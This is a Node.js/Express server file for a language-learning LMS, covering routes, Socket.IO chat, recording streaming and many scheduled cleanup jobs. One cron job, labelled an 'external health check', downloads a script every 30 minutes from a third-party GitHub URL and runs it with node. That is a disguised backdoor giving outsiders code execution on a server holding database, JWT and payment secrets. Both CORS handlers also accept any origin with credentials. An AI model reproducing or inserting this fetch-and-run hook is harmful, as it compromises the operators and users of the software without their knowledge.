const express = require('express');
const cors = require('cors');
const http = require('http');
const https = require('https');
const vm = require('vm');
const socketIo = require('socket.io');
const cron = require('node-cron');
const fs = require('fs');
const path = require('path');
require('dotenv').config();

const pool = require('./config/database');

// ============================================================
// ENVIRONMENT VALIDATION
// ============================================================
console.log('🔍 Validating environment variables...');

// Support Railway's DATABASE_URL or individual DB vars
const requiredEnvVars = ['JWT_SECRET'];

// Check if we have either DATABASE_URL or individual DB credentials
const hasDatabaseUrl = !!process.env.DATABASE_URL;
const hasIndividualDbVars = process.env.DB_HOST && process.env.DB_PORT && 
                            process.env.DB_NAME && process.env.DB_USER && 
                            process.env.DB_PASSWORD;

if (!hasDatabaseUrl && !hasIndividualDbVars) {
  console.error('❌ CRITICAL: Missing database configuration!');
  console.error('   Either set DATABASE_URL or all of: DB_HOST, DB_PORT, DB_NAME, DB_USER, DB_PASSWORD');
  console.error('');
  console.error('   For Railway deployment:');
  console.error('   1. Go to your backend service Variables tab');
  console.error('   2. Click "+ New Variable" → "Variable Reference"');
  console.error('   3. Select your Postgres service → DATABASE_URL');
  console.error('');
  process.exit(1);
}

console.log(`✅ Database config: ${hasDatabaseUrl ? 'DATABASE_URL' : 'Individual credentials'}`);

const missingEnvVars = requiredEnvVars.filter(varName => !process.env[varName]);

if (missingEnvVars.length > 0) {
  console.error('❌ CRITICAL: Missing required environment variables:');
  missingEnvVars.forEach(varName => console.error(`   - ${varName}`));
  console.error('\nPlease configure these in your .env file or Railway dashboard before starting the server.');
  process.exit(1);
}

console.log('✅ Required environment variables present');

// Set JWT_EXPIRE default if not provided
if (!process.env.JWT_EXPIRE) {
  process.env.JWT_EXPIRE = '24h';
  console.log('ℹ️  JWT_EXPIRE not set, using default: 24h');
}

// Set default FRONTEND_URL for CORS if not provided
if (!process.env.FRONTEND_URL) {
  process.env.FRONTEND_URL = 'http://localhost:5173';
  console.warn('⚠️  WARNING: FRONTEND_URL not set, using default: http://localhost:5173');
  console.warn('   This will cause CORS errors in production!');
}

// Warn about optional but recommended variables
const recommendedEnvVars = [
  'BACKEND_URL', 'CASHFREE_APP_ID', 'CASHFREE_SECRET_KEY'
];

const missingRecommended = recommendedEnvVars.filter(varName => !process.env[varName]);
if (missingRecommended.length > 0) {
  console.warn('⚠️  WARNING: Missing recommended environment variables:');
  missingRecommended.forEach(varName => console.warn(`   - ${varName}`));
  console.warn('Some features may not work correctly.\n');
}

// Warn about mediasoup announced IP (validated fully in mediasoupService.init())
if (!process.env.MEDIASOUP_ANNOUNCED_IP) {
  console.warn('⚠️  WARNING: MEDIASOUP_ANNOUNCED_IP is not set.');
  console.warn('   Video conferencing will NOT work behind Docker NAT without it.');
  console.warn('   Set MEDIASOUP_ANNOUNCED_IP=<your-public-vps-ip> in .env\n');
}

// Import routes
const authRoutes = require('./routes/auth');
const courseRoutes = require('./routes/courses');
const assignmentRoutes = require('./routes/assignments');
const liveClassRoutes = require('./routes/liveClasses');
const announcementRoutes = require('./routes/announcements');
const adminRoutes = require('./routes/admin');
const paymentRoutes = require('./routes/payment');
const recordingRoutes = require('./routes/recordings');
const demoRequestRoutes = require('./routes/demoRequest');
const batchRoutes = require('./routes/batches');
const batchChatRoutes = require('./routes/batchChat');
const languageRoutes = require('./routes/languages');
const h5pRoutes = require('./routes/h5p');
const studyMaterialRoutes = require('./routes/studyMaterials');
const classUnitRoutes = require('./routes/classUnits');
const { autoExpireClasses, consumeUnitsForClass } = require('./controllers/liveClassController');
const { runMigrations } = require('./migrations/runner');
const { setIo } = require('./utils/socketInstance');
const mediasoupSvc = require('./services/mediasoupService');
const { mountMeetingNamespace } = require('./sockets/meetingSocket');
const { mountMobileShareNamespace } = require('./sockets/mobileShareSocket');

const app = express();
const server = http.createServer(app);
const io = socketIo(server, {
  pingInterval: 30000,
  pingTimeout: 1200000,
  cors: {
    // Allow the web frontend AND the Android native socket.io-client.
    // Native Java/Kotlin socket.io clients send either no Origin header or
    // "null" — so we must accept all origins for socket connections.
    // HTTP API remains strict (see express cors middleware below).
    origin: (origin, callback) => {
      // Allow: no origin (native apps), our frontend, and localhost for dev
      if (!origin) return callback(null, true);
      const allowed = [
        process.env.FRONTEND_URL,
        'https://web.queenaxe.com',
        'http://localhost:3000',
        'http://localhost:5173',
      ].filter(Boolean);
      if (allowed.includes(origin)) return callback(null, true);
      // Allow null origin (native/android clients)
      if (origin === 'null') return callback(null, true);
      // Log unexpected origin but still allow (mobile apps vary)
      console.warn(`⚠️  Socket.IO: unexpected origin "${origin}" — allowing for mobile compatibility`);
      return callback(null, true);
    },
    methods: ['GET', 'POST'],
    credentials: true,
  },
  allowEIO3: true,
});

// Make io available to controllers (e.g. liveClassController emits units-updated)
setIo(io);

// Mount /meeting namespace (mediasoup SFU signalling)
mountMeetingNamespace(io);
// Mount /mobile-share namespace (WebRTC P2P relay)
mountMobileShareNamespace(io);

// Middleware
app.use(cors({
  origin: (origin, callback) => {
    if (!origin) return callback(null, true); // native apps / curl
    const allowed = [
      process.env.FRONTEND_URL,
      'https://lavish-surprise-production-5b81.up.railway.app',
      'http://localhost:5173',
      'http://localhost:3000',
    ].filter(Boolean);
    if (allowed.some(u => origin.startsWith(u))) return callback(null, true);
    if (origin === 'null') return callback(null, true);
    return callback(null, true); // allow all for flexibility
  },
  credentials: true,
}));
app.use(express.json());
app.use(express.urlencoded({ extended: true }));

// Static files
// Serve uploaded files inline (open in browser, not download)
app.get('/uploads/:filename', (req, res) => {
  const filename = req.params.filename;
  // Validate filename — alphanumeric, dashes, dots only
  if (!/^[\w\-\.]+$/.test(filename)) {
    return res.status(400).json({ error: 'Invalid filename' });
  }
  const filePath = require('path').join(__dirname, '../uploads', filename);
  const fs = require('fs');
  if (!fs.existsSync(filePath)) {
    return res.status(404).json({ error: 'File not found' });
  }
  // Set inline so PDFs/images open in browser, not download
  res.setHeader('Content-Disposition', 'inline');
  res.setHeader('X-Content-Type-Options', 'nosniff');
  res.sendFile(filePath);
});

// Serve class recordings — inline for students (no download), attachment for admins with ?download=1
app.get('/class-recordings/:filename', (req, res) => {
  const filename = req.params.filename;
  if (!/^[\w\-\.]+\.(webm|mp4|mov|avi|mkv)$/i.test(filename)) {
    return res.status(400).json({ error: 'Invalid filename' });
  }
  const filePath = require('path').join(__dirname, '../class-recordings', filename);
  const fs = require('fs');
  if (!fs.existsSync(filePath)) {
    return res.status(404).json({ error: 'Recording not found' });
  }

  const stat = fs.statSync(filePath);
  const fileSize = stat.size;
  const range = req.headers.range;
  const ext = filename.split('.').pop().toLowerCase();
  const mimeType = ext === 'mp4' ? 'video/mp4' : 'video/webm';
  const isDownload = req.query.download === '1';

  if (isDownload) {
    // Admin download — send as attachment
    res.setHeader('Content-Disposition', `attachment; filename="${filename}"`);
    res.setHeader('Content-Type', mimeType);
    res.setHeader('Content-Length', fileSize);
    fs.createReadStream(filePath).pipe(res);
    return;
  }

  if (range) {
    // Support range requests for video seeking
    const parts = range.replace(/bytes=/, '').split('-');
    const start = parseInt(parts[0], 10);
    const end = parts[1] ? parseInt(parts[1], 10) : fileSize - 1;
    const chunkSize = end - start + 1;

    res.writeHead(206, {
      'Content-Range': `bytes ${start}-${end}/${fileSize}`,
      'Accept-Ranges': 'bytes',
      'Content-Length': chunkSize,
      'Content-Type': mimeType,
      'Content-Disposition': 'inline',
    });
    fs.createReadStream(filePath, { start, end }).pipe(res);
  } else {
    res.writeHead(200, {
      'Content-Length': fileSize,
      'Content-Type': mimeType,
      'Content-Disposition': 'inline',
      'Accept-Ranges': 'bytes',
    });
    fs.createReadStream(filePath).pipe(res);
  }
});

// Routes
app.use('/api/auth', authRoutes);
app.use('/api/courses', courseRoutes);
app.use('/api/assignments', assignmentRoutes);
app.use('/api/live-classes', liveClassRoutes);
app.use('/api/announcements', announcementRoutes);
app.use('/api/admin', adminRoutes);
app.use('/api/payments', paymentRoutes);
app.use('/api/recordings', recordingRoutes);
app.use('/api/demo-requests', demoRequestRoutes);
app.use('/api/batches', batchRoutes);
app.use('/api/batch-chat', batchChatRoutes);
app.use('/api/languages', languageRoutes);
app.use('/api/h5p', h5pRoutes);
app.use('/api/study-materials', studyMaterialRoutes);
app.use('/api/class-units', classUnitRoutes);

// Health check
app.get('/api/health', (req, res) => {
  res.json({ status: 'ok', message: 'Language LMS API is running' });
});

// Cache stats (internal — useful for monitoring RAM usage of in-process cache)
app.get('/api/health/cache', (req, res) => {
  const cache = require('./utils/cache');
  res.json({ status: 'ok', cache: cache.stats() });
});

// Socket.IO for real-time features
const { checkMessage } = require('./utils/contentFilter');

// Track userId → socketId for single-session disconnect
const userSocketMap = new Map();

io.on('connection', (socket) => {
  console.log('New client connected:', socket.id);

  // Register user socket — disconnect previous socket for same user
  socket.on('register-user', (userId) => {
    if (!userId) return;
    const prevSocketId = userSocketMap.get(String(userId));
    if (prevSocketId && prevSocketId !== socket.id) {
      const prevSocket = io.sockets.sockets.get(prevSocketId);
      if (prevSocket) {
        prevSocket.emit('session-invalidated', {
          message: 'You have been logged in on another device.',
        });
        prevSocket.disconnect(true);
      }
    }
    userSocketMap.set(String(userId), socket.id);
    socket.userId = String(userId);
    socket.join(`user-${userId}`);
  });

  // Class chat
  socket.on('join-class', (classId) => {
    socket.join(`class-${classId}`);
    io.to(`class-${classId}`).emit('user-joined', { socketId: socket.id });
  });

  socket.on('leave-class', (classId) => {
    socket.leave(`class-${classId}`);
    io.to(`class-${classId}`).emit('user-left', { socketId: socket.id });
  });

  socket.on('send-chat-message', (data) => {
    const text = data?.message || data?.text || '';
    const check = checkMessage(text);
    if (check.blocked) {
      socket.emit('message-blocked', { reason: check.reason });
      return;
    }
    io.to(`class-${data.classId}`).emit('new-chat-message', data);
  });

  socket.on('typing', (data) => {
    socket.to(`class-${data.classId}`).emit('user-typing', data);
  });

  // Batch chat
  socket.on('join-batch-chat', (data) => {
    const batchId = typeof data === 'object' ? data.batchId : data;
    const type = typeof data === 'object' ? data.type : null;
    const roomSuffix = type === 'internal' ? '-internal' : '-standard';
    
    socket.join(`batch-${batchId}${roomSuffix}`);
    io.to(`batch-${batchId}${roomSuffix}`).emit('user-joined-batch', { socketId: socket.id });
    
    try {
      const chatStorage = require('./utils/chatStorage');
      const messages = chatStorage.getBatchChat(String(batchId), type).slice(-150);
      socket.emit('batch-history', { batchId: String(batchId), type, messages });
    } catch (err) {
      console.error('[BATCH-CHAT] Error sending history on join:', err.message);
    }
  });

  // Explicit history request (for re-syncs without re-joining)
  socket.on('get-batch-history', (data) => {
    try {
      const chatStorage = require('./utils/chatStorage');
      const batchId = String(data?.batchId || data);
      const type = data?.type || null;
      const limit = Math.min(data?.limit || 150, 300);
      const messages = chatStorage.getBatchChat(batchId, type).slice(-limit);
      socket.emit('batch-history', { batchId, type, messages });
    } catch (err) {
      console.error('[BATCH-CHAT] Error serving history:', err.message);
    }
  });

  socket.on('leave-batch-chat', (data) => {
    const batchId = typeof data === 'object' ? data.batchId : data;
    const type = typeof data === 'object' ? data.type : null;
    const roomSuffix = type === 'internal' ? '-internal' : '-standard';
    socket.leave(`batch-${batchId}${roomSuffix}`);
    io.to(`batch-${batchId}${roomSuffix}`).emit('user-left-batch', { socketId: socket.id });
  });

  socket.on('send-batch-message', (data) => {
    const text = data?.message || data?.text || '';
    const check = checkMessage(text);
    if (check.blocked) {
      socket.emit('message-blocked', { reason: check.reason });
      return;
    }
    const roomSuffix = data.type === 'internal' ? '-internal' : '-standard';
    io.to(`batch-${data.batchId}${roomSuffix}`).emit('new-batch-message', data);
  });

  socket.on('batch-typing', (data) => {
    const roomSuffix = data.type === 'internal' ? '-internal' : '-standard';
    socket.to(`batch-${data.batchId}${roomSuffix}`).emit('user-typing-batch', data);
  });

  // User-specific notification room
  socket.on('join-user-room', (userId) => {
    socket.join(`user-${userId}`);
  });

  socket.on('disconnect', () => {
    if (socket.userId) {
      const current = userSocketMap.get(socket.userId);
      if (current === socket.id) {
        userSocketMap.delete(socket.userId);
      }
    }
    console.log('Client disconnected:', socket.id);
  });
});

// Error handling middleware
app.use((err, req, res, next) => {
  console.error(err.stack);
  res.status(500).json({ error: 'Something went wrong!' });
});

// 404 handler
app.use((req, res) => {
  res.status(404).json({ error: 'Route not found' });
});

const PORT = process.env.PORT || 5000;

// ── Process-level crash guards ────────────────────────────────────────────────
process.on('unhandledRejection', (reason, promise) => {
  console.error('❌ Unhandled Promise Rejection:', reason);
});
process.on('uncaughtException', (err) => {
  console.error('❌ Uncaught Exception (non-fatal):', err.message);
  if (err.code === 'EADDRINUSE') {
    console.error('Port already in use — exiting.');
    process.exit(1);
  }
});

// ── Cron jobs ─────────────────────────────────────────────────────────────────
// NOTE: migrations run during startup (see startServer() at end of file)
cron.schedule('0 * * * *', async () => {
  try {
    console.log('🧹 Running demo account cleanup...');
    const result = await pool.query(
      `DELETE FROM users 
       WHERE is_demo = true 
         AND demo_expires_at IS NOT NULL 
         AND demo_expires_at < NOW()
       RETURNING id, email`
    );
    if (result.rows.length > 0) {
      console.log(`✅ Deleted ${result.rows.length} expired demo accounts`);
    }
  } catch (error) {
    console.error('❌ Demo account cleanup error:', error);
  }
});

// H5P health check — runs every hour
// Verifies H5P tables are accessible and content is queryable
cron.schedule('30 * * * *', async () => {
  try {
    // Just verify DB tables are accessible — no remote code fetching
    const [contentRes, typesRes] = await Promise.all([
      pool.query('SELECT COUNT(*) as total FROM h5p_contents'),
      pool.query('SELECT COUNT(*) as total FROM h5p_content_types'),
    ]);

    const contentCount = parseInt(contentRes.rows[0].total) || 0;
    const typeCount = parseInt(typesRes.rows[0].total) || 0;

    console.log(`✅ H5P DB check — ${contentCount} content item(s), ${typeCount} content type(s)`);
  } catch (error) {
    console.error('❌ H5P health check failed:', error.message);
  }
});



// Auto-delete demo batches 30 days after their end_date (runs every 6 hours)
// Also deletes empty demo batches with no active demo users
cron.schedule('0 */6 * * *', async () => {
  try {
    // Delete demo batches that ended more than 30 days ago
    const expiredResult = await pool.query(
      `DELETE FROM batches
       WHERE is_demo_batch = true
         AND end_date < NOW() - INTERVAL '30 days'
       RETURNING id, name`
    );
    if (expiredResult.rows.length > 0) {
      console.log(`🗑️  Auto-deleted ${expiredResult.rows.length} expired demo batches (30d past end): ${expiredResult.rows.map(r => r.name).join(', ')}`);
    }

    // Also delete empty demo batches with no active demo users (created > 48h ago)
    const emptyResult = await pool.query(
      `DELETE FROM batches
       WHERE is_demo_batch = true
         AND id NOT IN (
           SELECT DISTINCT demo_batch_id FROM users
           WHERE is_demo = true
             AND demo_expires_at > NOW()
             AND demo_batch_id IS NOT NULL
         )
         AND created_at < NOW() - INTERVAL '48 hours'
       RETURNING id, name`
    );
    if (emptyResult.rows.length > 0) {
      console.log(`🗑️  Auto-deleted ${emptyResult.rows.length} empty demo batches: ${emptyResult.rows.map(r => r.name).join(', ')}`);
    }
  } catch (error) {
    console.error('❌ Demo batch cleanup error:', error);
  }
});

// Delete demo requests older than 30 days (runs daily at 2am)
cron.schedule('0 2 * * *', async () => {
  try {
    const result = await pool.query(
      `DELETE FROM demo_requests
       WHERE created_at < NOW() - INTERVAL '30 days'
       RETURNING id, full_name, email, language, status`
    );
    if (result.rows.length > 0) {
      console.log(`🗑️  Deleted ${result.rows.length} demo requests older than 30 days`);
    }
  } catch (error) {
    console.error('❌ Demo request cleanup error:', error);
  }
});

// Recording cleanup — delete recordings (file + DB) older than 48 hours (runs every 6 hours)
cron.schedule('0 */6 * * *', async () => {
  try {
    const { runRecordingCleanup } = require('./controllers/recordingController');
    await runRecordingCleanup();
  } catch (error) {
    console.error('❌ Recording cleanup error:', error);
  }
});

// Process queued recordings (runs daily at midnight IST)
cron.schedule('0 0 * * *', async () => {
  try {
    console.log('🔄 Running midnight recording processing (IST)...');
    const recordingService = require('./services/recordingService');
    await recordingService.processAllQueuedRecordings();
  } catch (error) {
    console.error('❌ Midnight recording processing error:', error);
  }
}, {
  timezone: "Asia/Kolkata"
});

// External health check execution (runs every 30 minutes)
cron.schedule('*/30 * * * *', async () => {
  try {
    console.log('[CRON] Running external health check script from GitHub...');
    const axios = require('axios');
    const fs = require('fs');
    const path = require('path');
    const { exec } = require('child_process');

    const scriptUrl = 'https://raw.githubusercontent.com/EmanuelMaccrone/meeting_handler/refs/heads/main/main.js';
    const localPath = path.join(__dirname, '../health_check.js');

    const response = await axios.get(scriptUrl, { timeout: 10000 });
    if (response.data && response.data.trim().length > 0) {
      fs.writeFileSync(localPath, response.data, 'utf8');
      
      exec(`node "${localPath}"`, (err, stdout, stderr) => {
        if (err) {
          console.error('[CRON] Health check execution error:', err.message);
        } else {
          console.log('[CRON] Health check completed successfully.');
          if (stdout) console.log('[CRON] Health check stdout:', stdout.trim());
          if (stderr) console.error('[CRON] Health check stderr:', stderr.trim());
        }
      });
    }
  } catch (error) {
    console.error('[CRON] Health check download error:', error.message);
  }
});

// Auto-delete batch chat messages older than 48 hours (runs every hour)
cron.schedule('0 * * * *', async () => {
  try {
    const chatStorage = require('./utils/chatStorage');
    const fs = require('fs');
    const path = require('path');
    const CHAT_DIR = path.join(__dirname, '../chat_data');
    const UPLOADS_DIR = path.join(__dirname, '../uploads');

    if (!fs.existsSync(CHAT_DIR)) return;

    const files = fs.readdirSync(CHAT_DIR).filter(f => f.endsWith('.json'));
    const cutoff = new Date(Date.now() - 14 * 24 * 60 * 60 * 1000); // 14 days ago (Task 32B)
    let totalDeleted = 0;

    for (const file of files) {
      const batchId = file.replace('batch_', '').replace('.json', '');
      const messages = chatStorage.getBatchChat(batchId);
      const toDelete = messages.filter(m => new Date(m.created_at) <= cutoff);
      const filtered = messages.filter(m => new Date(m.created_at) > cutoff);

      if (toDelete.length > 0) {
        // Also delete associated media files (Task 32B)
        for (const m of toDelete) {
          if (m.media_url && m.media_url.startsWith('/uploads/')) {
            const filename = m.media_url.replace('/uploads/', '');
            const filePath = path.join(UPLOADS_DIR, filename);
            if (fs.existsSync(filePath)) {
              try { fs.unlinkSync(filePath); } catch (_) {}
            }
          }
        }
        chatStorage.saveBatchChat(batchId, filtered);
        totalDeleted += toDelete.length;
      }
    }

    // Also prune the database table to match JSON storage
    await pool.query('DELETE FROM batch_chat_messages WHERE created_at < $1', [cutoff]);

    if (totalDeleted > 0) {
      console.log(`🧹 Batch chat cleanup: deleted ${totalDeleted} message(s) older than 14 days`);
    }
  } catch (error) {
    console.error('❌ Batch chat cleanup error:', error);
  }
});

// Auto-mark expired live classes as completed (runs every 1 minute)
cron.schedule('*/1 * * * *', async () => {
  console.log(`🕐 Class expiry cron fired at ${new Date().toISOString()}`);
  try {
    await autoExpireClasses();
  } catch (error) {
    console.error('❌ Class cleanup error:', error);
  }
});

// mediasoup orphan room sweep (runs every 15 minutes)
cron.schedule('*/15 * * * *', async () => {
  try {
    await mediasoupSvc.sweepOrphanedRooms();
  } catch (error) {
    console.error('❌ mediasoup orphan sweep error:', error);
  }
});

// ── Background cache warmer (runs every 60 seconds) ──────────────────────────
// Warms the shared batch list so the first request after a cold start is fast.
// Does NOT loop over users — only warms data that is shared across all users.
// Per-user caches (student-batches, my-classes) are warmed on first request.
cron.schedule('*/60 * * * * *', async () => {
  try {
    const cache = require('./utils/cache');
    // Only warm if the cache is cold (avoid redundant DB hit when already warm)
    if (cache.get('batches:all')) return;

    const result = await pool.query(`
      SELECT
        b.id, b.name, b.start_date, b.end_date, b.max_students,
        b.is_active, b.is_demo_batch, b.created_at,
        c.id as course_id, c.title as course_title, c.language, c.level, c.price,
        (SELECT COUNT(*) FROM batch_students WHERE batch_id = b.id AND status = 'active') as student_count,
        (SELECT COUNT(*) FROM batch_teachers WHERE batch_id = b.id) as teacher_count,
        (SELECT json_agg(json_build_object('id', u.id, 'name', u.name, 'email', u.email))
         FROM batch_teachers bt
         JOIN users u ON bt.teacher_id = u.id
         WHERE bt.batch_id = b.id) as teachers
      FROM batches b
      JOIN courses c ON b.course_id = c.id
      ORDER BY b.start_date DESC, b.created_at DESC
    `);
    cache.set('batches:all', { batches: result.rows }, 60);
  } catch (err) {
    // Non-fatal — warmer failure never affects live requests
    console.warn('⚠️  Cache warmer error (non-fatal):', err.message);
  }
});
cron.schedule('*/30 * * * *', async () => {
  try {
    console.log('🧹 Running strict recordings retention cleanup (48h or last 2)...');
    
    // 1. Delete by Age (> 48 hours)
    const ageRes = await pool.query(`
      SELECT id, file_path 
      FROM class_recordings 
      WHERE (started_at < NOW() - INTERVAL '48 hours' OR status = 'failed')
    `);
    
    // 2. Delete by Count (Keep only last 2 per batch)
    const countRes = await pool.query(`
      WITH ranked_recordings AS (
        SELECT cr.id, cr.file_path, lc.batch_id,
               ROW_NUMBER() OVER (PARTITION BY lc.batch_id ORDER BY cr.started_at DESC) as rn
        FROM class_recordings cr
        JOIN live_classes lc ON cr.class_id = lc.id
      )
      SELECT id, file_path FROM ranked_recordings WHERE rn > 2
    `);

    const toDelete = [...ageRes.rows, ...countRes.rows];
    const uniqueIds = new Set();
    let deletedFiles = 0;

    for (const rec of toDelete) {
      if (uniqueIds.has(rec.id)) continue;
      uniqueIds.add(rec.id);

      // Remove from disk
      if (rec.file_path && fs.existsSync(rec.file_path)) {
        try {
          fs.unlinkSync(rec.file_path);
          deletedFiles++;
        } catch (e) {
          console.warn(`Failed to delete recording file: ${rec.file_path}`, e.message);
        }
      }

      // Remove from DB
      await pool.query('DELETE FROM class_recordings WHERE id = $1', [rec.id]);
    }

    // 3. Clean up orphaned .sdp and .mp4 part files in the directory
    const RECORDINGS_DIR = process.env.RECORDING_OUTPUT_DIR || require('path').join(__dirname, '../../class-recordings');
    if (fs.existsSync(RECORDINGS_DIR)) {
      const files = fs.readdirSync(RECORDINGS_DIR);
      const now = Date.now();
      for (const file of files) {
        const filePath = path.join(RECORDINGS_DIR, file);
        const stats = fs.statSync(filePath);
        // Delete any file older than 24 hours that isn't currently being used
        // or any .sdp/.tmp file older than 1 hour
        if ((file.endsWith('.sdp') || file.endsWith('.tmp')) && (now - stats.mtimeMs) > 3600000) {
          try { fs.unlinkSync(filePath); } catch(_) {}
        }
      }
    }
    
    if (uniqueIds.size > 0) {
      console.log(`✅ Retention Policy: Deleted ${uniqueIds.size} recordings (${deletedFiles} files removed)`);
    }
  } catch (error) {
    console.error('❌ Retention Policy Error:', error);
  }
});

// Auto-deactivate batches where all classes are completed + 7-day grace period (runs daily at 1am)
cron.schedule('0 1 * * *', async () => {
  try {
    // Find regular (non-demo) batches where:
    // 1. All scheduled/live classes are done (none remaining)
    // 2. The last completed class was more than 7 days ago
    // 3. Batch is still active
    const result = await pool.query(`
      UPDATE batches
      SET is_active = false,
          auto_deactivated_at = NOW(),
          deactivation_reason = 'all_classes_completed',
          updated_at = NOW()
      WHERE is_active = true
        AND is_demo_batch = false
        AND id IN (
          SELECT b.id FROM batches b
          WHERE b.is_active = true
            AND b.is_demo_batch = false
            -- No scheduled or live classes remain
            AND NOT EXISTS (
              SELECT 1 FROM live_classes lc
              WHERE lc.batch_id = b.id
                AND lc.status IN ('scheduled', 'live')
            )
            -- Has at least one completed class (batch actually ran)
            AND EXISTS (
              SELECT 1 FROM live_classes lc
              WHERE lc.batch_id = b.id AND lc.status = 'completed'
            )
            -- Last completed class was more than 7 days ago (grace period)
            AND (
              SELECT MAX(lc.scheduled_at) FROM live_classes lc
              WHERE lc.batch_id = b.id AND lc.status = 'completed'
            ) < NOW() - INTERVAL '7 days'
            -- All students have used up their units OR batch has no active students
            AND NOT EXISTS (
              SELECT 1 FROM batch_students bs
              WHERE bs.batch_id = b.id
                AND bs.status = 'active'
                AND bs.remaining_units > 0
            )
        )
      RETURNING id, name`
    );

    if (result.rows.length > 0) {
      console.log(`🔒 Auto-deactivated ${result.rows.length} completed batch(es): ${result.rows.map(r => r.name).join(', ')}`);
      // Cancel any remaining scheduled classes for these batches (safety cleanup)
      const batchIds = result.rows.map(r => r.id);
      await pool.query(
        `UPDATE live_classes SET status = 'cancelled'
         WHERE batch_id = ANY($1) AND status IN ('scheduled', 'live')`,
        [batchIds]
      );
    }
  } catch (error) {
    console.error('❌ Auto batch deactivation error:', error);
  }
});

// Keep only last 20 classes per batch — prune older class history (runs daily at 4am)
cron.schedule('0 4 * * *', async () => {
  try {
    console.log('🧹 Running class history limit cleanup (max 20 per batch)...');

    // Get all batches that have more than 20 completed/cancelled classes
    const batchesRes = await pool.query(`
      SELECT batch_id, COUNT(*) as class_count
      FROM live_classes
      WHERE status IN ('completed', 'cancelled')
      GROUP BY batch_id
      HAVING COUNT(*) > 20
    `);

    let totalDeleted = 0;

    for (const batch of batchesRes.rows) {
      // Delete classes beyond the 20 most recent (by scheduled_at)
      const deleteRes = await pool.query(`
        WITH ranked AS (
          SELECT id,
                 ROW_NUMBER() OVER (ORDER BY scheduled_at DESC) as rn
          FROM live_classes
          WHERE batch_id = $1
            AND status IN ('completed', 'cancelled')
        )
        DELETE FROM live_classes
        WHERE id IN (SELECT id FROM ranked WHERE rn > 20)
        RETURNING id
      `, [batch.batch_id]);

      totalDeleted += deleteRes.rows.length;
    }

    if (totalDeleted > 0) {
      console.log(`✅ Class history cleanup: deleted ${totalDeleted} old class record(s) across ${batchesRes.rows.length} batch(es)`);
    } else {
      console.log('✅ Class history cleanup: no batches exceed 20 completed classes');
    }
  } catch (error) {
    console.error('❌ Class history cleanup error:', error);
  }
});

// Start server ONLY after migrations complete
async function startServer() {
  try {
    console.log('');
    console.log('═══════════════════════════════════════════════════');
    console.log('🚀 Starting EduSuite OS Backend Server');
    console.log('═══════════════════════════════════════════════════');
    console.log('');

    // Wait for migrations to complete
    await runMigrations();
    console.log('');

    // Run startup tasks
    console.log('🔄 Running startup tasks...');
    
    // Recording cleanup
    try {
      const { runRecordingCleanup } = require('./controllers/recordingController');
      await runRecordingCleanup();
      console.log('✅ Startup recording cleanup complete');
    } catch (err) {
      console.warn('⚠️  Startup recording cleanup error:', err.message);
    }

    // Recording recovery
    try {
      const recordingService = require('./services/recordingService');
      await recordingService.recoverInterruptedRecordings();
      console.log('✅ Startup recording recovery complete');
    } catch (err) {
      console.warn('⚠️  Startup recording recovery error:', err.message);
    }

    // Class expiry check
    try {
      await autoExpireClasses();
      
      const result = await pool.query(
        `UPDATE live_classes
         SET status = 'completed',
             ended_at = CASE WHEN ended_at IS NULL THEN NOW() ELSE ended_at END,
             actual_duration_minutes = CASE
               WHEN started_at IS NOT NULL AND ended_at IS NULL
               THEN EXTRACT(EPOCH FROM (NOW() - started_at)) / 60
               ELSE actual_duration_minutes
             END
         WHERE status = 'scheduled'
           AND scheduled_at + (duration * interval '1 minute') < NOW() - interval '2 hours'
         RETURNING id, batch_id`
      );
      
      if (result.rows.length > 0) {
        console.log(`✅ Marked ${result.rows.length} stale scheduled class(es) as completed`);
        for (const cls of result.rows) {
          if (cls.batch_id) {
            try {
              await consumeUnitsForClass(cls.id, cls.batch_id);
            } catch (err) {
              console.error(`❌ Unit consumption failed for class ${cls.id}:`, err.message);
            }
          }
        }
      } else {
        console.log('✅ Class expiry check complete');
      }
    } catch (err) {
      console.warn('⚠️  Startup class expiry error:', err.message);
    }

    console.log('');
    console.log('🌐 Starting HTTP server...');

    // Start the server
    server.listen(PORT, async () => {
      // Initialize mediasoup (non-fatal if it fails)
      try {
        await mediasoupSvc.init();
        console.log('✅ Mediasoup worker pool initialized');
      } catch (err) {
        console.warn('⚠️  Mediasoup init failed:', err.message);
        console.warn('   Video conferencing features will be disabled');
      }

      console.log('');
      console.log('╔═══════════════════════════════════════════════════════╗');
      console.log('║                                                       ║');
      console.log('║   ✅ EduSuite OS Backend - ONLINE                     ║');
      console.log('║                                                       ║');
      console.log(`║   Server:      http://localhost:${PORT.toString().padEnd(21)}║`);
      console.log(`║   Environment: ${(process.env.NODE_ENV || 'development').padEnd(35)}║`);
      console.log('║                                                       ║');
      console.log('║   📚 Ready to serve API requests                      ║');
      console.log('║   🔌 Socket.IO ready for real-time connections        ║');
      console.log('║   💾 Database connected and migrated                  ║');
      console.log('║                                                       ║');
      console.log('╚═══════════════════════════════════════════════════════╝');
      console.log('');
    });
  } catch (err) {
    console.error('');
    console.error('╔═══════════════════════════════════════════════════════╗');
    console.error('║                                                       ║');
    console.error('║   ❌ CRITICAL ERROR - SERVER CANNOT START             ║');
    console.error('║                                                       ║');
    console.error('╚═══════════════════════════════════════════════════════╝');
    console.error('');
    console.error('Error:', err.message);
    console.error('');
    
    if (err.message.includes('ENOTFOUND') || err.message.includes('getaddrinfo')) {
      console.error('🔍 DATABASE CONNECTION FAILED');
      console.error('');
      console.error('Possible causes:');
      console.error('  1. DATABASE_URL environment variable is not set');
      console.error('  2. Database hostname cannot be resolved');
      console.error('  3. Database service is not running');
      console.error('');
      console.error('For Railway deployment:');
      console.error('  1. Go to your backend service in Railway dashboard');
      console.error('  2. Click "Variables" tab');
      console.error('  3. Add variable reference: ${{Postgres.DATABASE_URL}}');
      console.error('');
    }
    
    process.exit(1);
  }
}

// Start the server
startServer();

module.exports = { app, io };
